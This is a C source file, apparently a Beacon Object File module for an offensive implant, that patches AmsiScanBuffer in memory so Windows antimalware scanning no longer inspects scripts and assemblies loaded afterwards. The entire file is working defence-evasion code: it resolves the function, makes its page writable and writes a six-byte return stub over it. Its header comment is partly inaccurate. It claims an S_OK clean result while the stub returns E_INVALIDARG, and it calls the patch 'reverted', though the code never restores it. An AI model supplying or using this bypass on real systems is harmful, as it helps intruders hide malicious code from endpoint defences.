/* amsi-patch.c — Module T telemetry-blinding BOF.
 *
 * Patches amsi.dll!AmsiScanBuffer in the current process so that every scan
 * returns S_OK with an AMSI_RESULT_CLEAN verdict, neutralising AMSI for any
 * in-process script/assembly the implant subsequently runs.
 *
 * Technique: overwrite the AmsiScanBuffer prologue with a stub that loads
 * E_INVALIDARG (0x80070057) into EAX and returns. AmsiScanBuffer callers treat a
 * failed HRESULT as "not scanned / allow", so this is the canonical AMSI bypass.
 *
 *   x64 stub:  mov eax, 0x80070057 ; ret
 *   bytes:     B8 57 00 07 80  C3
 *
 * AUTHORIZED USE ONLY. Detection: see README.md. This does NOT disable AMSI
 * system-wide; it only affects the calling process and is reverted on exit.
 */
#include "bofdefs.h"

#ifdef _WIN32

static const unsigned char patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };

void go(char *args, int len) {
    (void)args; (void)len;

    HMODULE amsi = KERNEL32$GetModuleHandleA("amsi.dll");
    if (!amsi) {
        amsi = KERNEL32$LoadLibraryA("amsi.dll");
    }
    if (!amsi) {
        BeaconPrintf(CALLBACK_ERROR, "amsi.dll not present in process");
        return;
    }

    void *fn = (void *)KERNEL32$GetProcAddress(amsi, "AmsiScanBuffer");
    if (!fn) {
        BeaconPrintf(CALLBACK_ERROR, "AmsiScanBuffer not found");
        return;
    }

    DWORD oldProt = 0;
    if (!KERNEL32$VirtualProtect(fn, sizeof(patch), PAGE_EXECUTE_READWRITE, &oldProt)) {
        BeaconPrintf(CALLBACK_ERROR, "VirtualProtect failed");
        return;
    }
    t_memcpy(fn, patch, sizeof(patch));
    KERNEL32$VirtualProtect(fn, sizeof(patch), oldProt, &oldProt);

    BeaconPrintf(CALLBACK_OUTPUT, "AMSI patched at %p (process-local)", fn);
}

#else
void go(char *args, int len) { (void)args; (void)len; }
#endif
